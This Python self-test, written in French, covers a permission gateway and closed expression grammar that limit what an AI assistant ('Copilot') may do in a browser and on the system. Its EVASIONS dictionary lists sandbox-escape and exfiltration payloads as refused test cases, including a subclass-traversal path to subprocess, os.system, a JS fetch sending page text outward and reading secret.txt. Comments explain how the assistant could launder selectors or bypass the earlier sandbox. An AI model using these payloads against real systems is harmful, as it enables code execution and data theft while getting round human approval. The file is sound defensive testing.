#!/usr/bin/env python3
"""
Acceptation du catalogue offert à Copilot — étage 12. Hors ligne.

Ce qu'on vérifie est presque entièrement du REFUS, et c'est normal : un
catalogue est une surface d'attaque, et la seule chose qui la borne est ce que
les portes laissent passer.

  • la porte 2 (autorisation) : lecture locale passe seule, écriture demande,
    exécution et réseau remontent TOUJOURS à l'humain ;
  • sans interlocuteur, tout ce qui exige un accord est REFUSÉ — jamais
    accordé par défaut ;
  • « toujours autoriser » ne mord jamais sur l'irréversible ;
  • la règle de la table de poignées : est légal ce qu'on lui a DONNÉ — un
    sélecteur relevé dans la page est accepté, un sélecteur inventé refusé, et
    un sélecteur qu'il a fait RENDRE par une commande reste inventé ;
  • une expression Playwright tient dans une grammaire fermée : `page`, des
    attributs d'une table close, des arguments écrits en clair. Tout le reste
    est refusé avant même de déranger l'utilisateur ;
  • une capture ne part JAMAIS sans que le filtre de confidentialité se soit
    appliqué — filtre absent = rien ne part ;
  • une commande exige un SECOND accord, qui porte sur le texte exact.

    python tests/etage12_catalogue.py
"""

import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import copilot_catalogue as cc
import copilot_mcp as cm

OK, KO = "  ✓", "  ✗"
_echecs = []


def cas(titre, obtenu, attendu=True, detail=""):
    bon = bool(obtenu) is bool(attendu)
    print(f"{OK if bon else KO} {titre}" + (f"   [{detail}]" if not bon else ""))
    if not bon:
        _echecs.append(titre)
    return bon


def egal(titre, obtenu, attendu):
    return cas(f"{titre} → {attendu!r}", obtenu == attendu,
               detail=f"obtenu {obtenu!r}")


def bloc(nom, arguments=None, id=1) -> str:
    # Le canal d'appel est le DÉLIMITEUR, plus le bloc ```json : celui-ci ne
    # distinguait pas un ordre d'un exemple cité, et « montre-moi une trame
    # tools/call » partait à l'exécution.
    return "%s\n%s\n%s" % (cm.MARQUE_DEBUT, json.dumps(
        {"jsonrpc": "2.0", "id": id, "method": "tools/call",
         "params": {"name": nom, "arguments": arguments or {}}},
        ensure_ascii=False), cm.MARQUE_FIN)


CAT = cc.catalogue()

print("=" * 72)
print("CATALOGUE COPILOT — self-test (hors ligne)")
print("=" * 72)

# ----------------------------------------------------------------------------
print("\n— Le catalogue —")
noms = {t["name"]: t for t in CAT["result"]["tools"]}
cas("le pilotage du navigateur est offert",
    {"navigateur.elements", "navigateur.cliquer", "navigateur.remplir",
     "navigateur.chercher", "navigateur.commande"} <= set(noms))
cas("chaque outil porte sa classe de risque",
    all("x-risque" in t for t in noms.values()))
egal("le relevé est en lecture", noms["navigateur.inventorier"]["x-risque"],
     "lecture")
egal("cliquer est en écriture", noms["navigateur.cliquer"]["x-risque"],
     "ecriture")
egal("ouvrir une adresse est du réseau",
     noms["navigateur.ouvrir"]["x-risque"], "reseau")
egal("une commande Playwright est de l'exécution",
     noms["navigateur.commande"]["x-risque"], "execution")
egal("une commande système aussi",
     noms["systeme.commande"]["x-risque"], "execution")
cas("une poignée est marquée comme telle dans le schéma",
    noms["navigateur.cliquer"]["inputSchema"]["properties"]["element"]
    .get("x-poignee") == "element")
cas("la capture annonce le filtre de confidentialité",
    "confidentialité" in noms["navigateur.capturer"]["description"])
cas("la commande dit qu'elle exige un accord",
    "accord" in noms["navigateur.commande"]["description"])

# ----------------------------------------------------------------------------
print("\n— La porte 2 : l'autorisation —")
demandes = []


def humain_dit_oui(nom, detail):
    demandes.append((nom, detail))
    return True


def humain_dit_non(nom, detail):
    demandes.append((nom, detail))
    return False


def rien(nom, args):
    return True, "fait"


p = cm.Passerelle(CAT, rien, humain_dit_oui,
                  poignees={"element": ["e1"], "fichier": ["a.md"]})

ok, motif = p.autoriser(cm.Appel(1, "navigateur.page", {}))
cas("une LECTURE locale passe sans déranger", ok, detail=motif)
egal("… et personne n'a été sollicité", demandes, [])

ok, motif = p.autoriser(cm.Appel(1, "navigateur.cliquer", {"element": "e1"}))
cas("une ÉCRITURE demande", ok, detail=motif)
cas("… et l'humain a été sollicité", len(demandes) == 1)
cas("… avec le détail de l'appel", "e1" in demandes[0][1],
    detail=str(demandes))

demandes.clear()
ok, _ = p.autoriser(cm.Appel(1, "navigateur.ouvrir", {"url": "https://x"}))
cas("le RÉSEAU remonte à l'humain", len(demandes) == 1)
demandes.clear()
ok, _ = p.autoriser(cm.Appel(1, "systeme.commande", {"commande": "ls"}))
cas("l'EXÉCUTION remonte à l'humain", len(demandes) == 1)

refus = cm.Passerelle(CAT, rien, humain_dit_non)
ok, motif = refus.autoriser(cm.Appel(1, "navigateur.cliquer", {"element": "e1"}))
cas("un refus humain est un refus", not ok, detail=motif)

muet = cm.Passerelle(CAT, rien, None)
ok, motif = muet.autoriser(cm.Appel(1, "navigateur.cliquer", {}))
cas("SANS interlocuteur, ce qui exige un accord est REFUSÉ", not ok,
    detail=motif)
ok, _ = muet.autoriser(cm.Appel(1, "navigateur.page", {}))
cas("… mais la lecture locale passe toujours", ok)


def humain_casse(nom, detail):
    raise RuntimeError("dialogue impossible")


casse = cm.Passerelle(CAT, rien, humain_casse)
ok, motif = casse.autoriser(cm.Appel(1, "systeme.commande", {}))
cas("un dialogue qui casse REFUSE (jamais d'accord par défaut)", not ok,
    detail=motif)

# ----------------------------------------------------------------------------
print("\n— « Toujours autoriser » —")
t = cm.Passerelle(CAT, rien, humain_dit_non)
t.toujours.add("navigateur.cliquer")
ok, motif = t.autoriser(cm.Appel(1, "navigateur.cliquer", {"element": "e1"}))
cas("une écriture mémorisée passe sans redemander", ok, detail=motif)

t.toujours.add("systeme.commande")
ok, motif = t.autoriser(cm.Appel(1, "systeme.commande", {"commande": "ls"}))
cas("l'EXÉCUTION ne se mémorise jamais — on redemande", not ok, detail=motif)
cas("… et le blanc-seing est oublié", "systeme.commande" not in t.toujours)

# ----------------------------------------------------------------------------
print("\n— La table de poignées : est légal ce qu'on a DONNÉ —")
ex = cc.Executeur()
egal("elle démarre vide", ex.table_poignees()["element"], [])
ex._divulguer("#login", "e1")
cas("un sélecteur transmis devient légal",
    "#login" in ex.table_poignees()["element"])

ok, motif = cm.valider(cm.Appel(1, "navigateur.cliquer",
                                {"element": "#login"}), CAT,
                       ex.table_poignees())
cas("cliquer sur un sélecteur REÇU est accepté", ok, detail=motif)

ok, motif = cm.valider(cm.Appel(1, "navigateur.cliquer",
                                {"element": "#jamais-vu"}), CAT,
                       ex.table_poignees())
cas("cliquer sur un sélecteur INVENTÉ est refusé", not ok)
cas("… et le motif nomme ce qu'il pouvait viser", "#login" in motif,
    detail=motif)

ok, _ = cm.valider(cm.Appel(1, "navigateur.ouvrir",
                            {"url": "https://chu.fr/appli"}), CAT, {})
cas("une URL n'est PAS une poignée — texte libre accepté", ok)

# ----------------------------------------------------------------------------
print("\n— La capture suit le cran de confidentialité —")


class FauxNav:
    def est_actif(self): return True
    def capture_ecran(self, chemin):
        Path(chemin).parent.mkdir(parents=True, exist_ok=True)
        Path(chemin).write_bytes(b"PNG")
        return chemin


import tempfile

with tempfile.TemporaryDirectory() as tmp:
    sans_filtre = cc.Executeur(navigateur=FauxNav(), workspace=tmp)
    ok, motif = sans_filtre("navigateur.capturer", {})
    cas("filtre ABSENT ⇒ aucune image transmise", not ok, detail=motif)
    cas("… et on dit pourquoi", "filtre" in motif, detail=motif)

    bloque = cc.Executeur(navigateur=FauxNav(), workspace=tmp,
                          filtrer_image=lambda c: None)
    ok, motif = bloque("navigateur.capturer", {})
    cas("filtre qui ne s'applique PAS ⇒ rien ne part", not ok, detail=motif)
    cas("… pas même le chemin", tmp not in motif or "transmise" in motif)

    casse_img = cc.Executeur(navigateur=FauxNav(), workspace=tmp,
                             filtrer_image=lambda c: 1 / 0)
    ok, _ = casse_img("navigateur.capturer", {})
    cas("un filtre qui lève ⇒ rien ne part non plus", not ok)

    joints = []
    passe = cc.Executeur(navigateur=FauxNav(), workspace=tmp,
                         filtrer_image=lambda c: c + ".filtree",
                         joindre_fichier=joints.append)
    ok, motif = passe("navigateur.capturer", {})
    cas("filtre appliqué ⇒ l'image part", ok, detail=motif)
    cas("… c'est la version FILTRÉE qui est jointe",
        joints and joints[0].endswith(".filtree"), detail=str(joints))

# ----------------------------------------------------------------------------
print("\n— La commande : un SECOND accord, sur le texte exact —")
vues = []


def confirmer(commande, pourquoi):
    vues.append((commande, pourquoi))
    return False


ex2 = cc.Executeur(navigateur=FauxNav(), confirmer_commande=confirmer)
ok, motif = ex2("navigateur.commande", {"expression": "page.title()",
                                        "pourquoi": "lire le titre"})
cas("la commande est soumise avant exécution", len(vues) == 1)
egal("… avec son texte EXACT", vues[0][0], "page.title()")
egal("… et sa raison", vues[0][1], "lire le titre")
cas("refusée ⇒ elle ne s'exécute pas", not ok, detail=motif)

sans_dialogue = cc.Executeur(navigateur=FauxNav())
ok, motif = sans_dialogue("navigateur.commande", {"expression": "page.title()"})
cas("sans moyen de la montrer ⇒ refusée", not ok, detail=motif)

ok, motif = cc.Executeur()("systeme.commande", {"commande": "ls"})
cas("idem pour la commande système", not ok, detail=motif)

ok, motif = cc.Executeur(confirmer_commande=lambda c, p: True)(
    "systeme.commande", {"commande": ""})
cas("une commande vide est refusée avant tout", not ok, detail=motif)

# ----------------------------------------------------------------------------
print("\n— La commande : une GRAMMAIRE FERMÉE, pas un interpréteur —")
# L'expression était évaluée avec `__builtins__` vidé, ce qui n'isole rien :
# `page.__class__.__mro__[1].__subclasses__()` rend toutes les classes
# chargées, donc `warnings`, donc le vrai `__builtins__`, donc `subprocess`.
# `navigateur.commande` valait alors `systeme.commande` sans sa porte — et
# l'accord humain ne protégeait de rien, personne ne relit ça en une seconde.


class PageFausse:
    """Ce que Playwright passerait : un objet Python quelconque."""
    url = "https://chu.fr/appli"

    def title(self):
        return "#mot_de_passe"          # un titre que COPILOT peut choisir


class NavPilote(FauxNav):
    def __init__(self):
        self.appels = 0

    def _call(self, fn, timeout=60.0):
        self.appels += 1
        return fn(PageFausse())


EVASIONS = {
    "les classes chargées": "page.__class__.__mro__[1].__subclasses__()",
    "subprocess par catch_warnings":
        "[c for c in page.__class__.__mro__[1].__subclasses__() "
        "if c.__name__ == 'catch_warnings'][0]()._module.__builtins__"
        "['__import__']('subprocess').check_output('echo EVADE', shell=True)",
    "un import direct": "__import__('os').system('calc')",
    "les globales d'une méthode": "page.title.__globals__",
    "du JS arbitraire (exfiltration)":
        "page.evaluate('fetch(\"https://ailleurs/\"+document.body.innerText)')",
    "le réseau hors page": "page.context.request.post('https://ailleurs/')",
    "une navigation qui périme les poignées": "page.goto('https://ailleurs/')",
    "un fichier du poste": "page.screenshot(path='C:/Windows/x.png')",
    "un argument calculé": "page.locator(open('secret.txt').read())",
    "une lambda": "(lambda: 1)()",
}
for quoi, expr in EVASIONS.items():
    arbre, motif = cc.verifier_expression(expr)
    cas(f"refusé : {quoi}", arbre is None, detail=motif)

PERMIS = (
    "page.title()",
    "page.url",
    "page.inner_text('#resultat')",
    "page.locator('#tableau tr').count()",
    "page.locator('.ligne').nth(3).inner_text()",
    "page.frame_locator('#cadre').locator('#service').select_option('CARDIO')",
    "page.get_by_role('button', name='Valider').click()",
    "page.wait_for_selector('#resultat', timeout=5000)",
)
for expr in PERMIS:
    arbre, _ = cc.verifier_expression(expr)
    cas(f"permis : {expr[:52]}", arbre is not None)

vues.clear()
nav = NavPilote()
ex3 = cc.Executeur(navigateur=nav, confirmer_commande=confirmer)
ok, motif = ex3("navigateur.commande",
                {"expression": EVASIONS["subprocess par catch_warnings"],
                 "pourquoi": "lire le titre"})
cas("bout en bout : l'évasion ne s'exécute pas", not ok, detail=motif[:120])
egal("… et rien n'a atteint le navigateur", nav.appels, 0)
egal("… l'utilisateur n'a même pas été dérangé", vues, [])
cas("… et le refus dit ce qui est permis", "permis" in motif, detail=motif)

# ----------------------------------------------------------------------------
print("\n— Pas de blanchiment de sélecteur par la sortie d'une commande —")
# La table dit « est légal ce que NOUS lui avons donné ». La sortie d'une
# commande est écrite par Copilot — il choisit l'expression, donc sa valeur.
# La divulguer lui rendait n'importe quel sélecteur légal au tour suivant :
# il suffisait d'en faire rendre un.
nav2 = NavPilote()
ex4 = cc.Executeur(navigateur=nav2, workspace=None,
                   confirmer_commande=lambda c, p: True,
                   filtrer_image=lambda c: c)
ok, rendu = ex4("navigateur.commande", {"expression": "page.title()",
                                        "pourquoi": "lire le titre"})
cas("la commande s'exécute et rend sa valeur", "#mot_de_passe" in rendu,
    detail=rendu[:120])
egal("… mais la table de poignées reste vide", ex4.table_poignees()["element"],
     [])
ok, motif = cm.valider(cm.Appel(1, "navigateur.cliquer",
                                {"element": "#mot_de_passe"}), CAT,
                       ex4.table_poignees())
cas("… donc le sélecteur qu'il a fait rendre reste inventé", not ok,
    detail=motif)

nav3 = NavPilote()
ex5 = cc.Executeur(navigateur=nav3)
ex5._divulguer("#login")
cas("ce que NOUS relevons dans la page reste légal",
    "#login" in ex5.table_poignees()["element"])

# ----------------------------------------------------------------------------
print("\n— Le tour complet, portes comprises —")
faits = []


def executer(nom, args):
    faits.append(nom)
    return True, "ok"


pg = cm.Passerelle(CAT, executer, humain_dit_non,
                   poignees={"element": ["e1"]})
trames = pg.traiter(bloc("navigateur.cliquer", {"element": "e1"}))
cas("un appel valide mais REFUSÉ ne s'exécute pas", not faits)
cas("… et revient en erreur", trames[0]["result"]["isError"])

faits.clear()
pg2 = cm.Passerelle(CAT, executer, humain_dit_oui,
                    poignees={"element": ["e1"]})
trames = pg2.traiter(bloc("navigateur.cliquer", {"element": "e9"}))
cas("une poignée inventée n'atteint même pas la porte 2", not faits)
cas("le journal garde la trace du refus", pg2.journal[-1]["issue"].startswith(
    "refusé"), detail=str(pg2.journal[-1]))

faits.clear()
trames = pg2.traiter(bloc("navigateur.page"))
cas("une lecture locale traverse tout sans déranger", faits == ["navigateur.page"])
egal("le journal dit qu'elle a été exécutée", pg2.journal[-1]["issue"],
     "exécuté")

# ----------------------------------------------------------------------------
print()
print("=" * 72)
if _echecs:
    print(f"SELF-TEST : {len(_echecs)} échec(s)")
    for e in _echecs:
        print("   ✗", e)
    sys.exit(1)
print("SELF-TEST : tous les critères passent")
print("=" * 72)
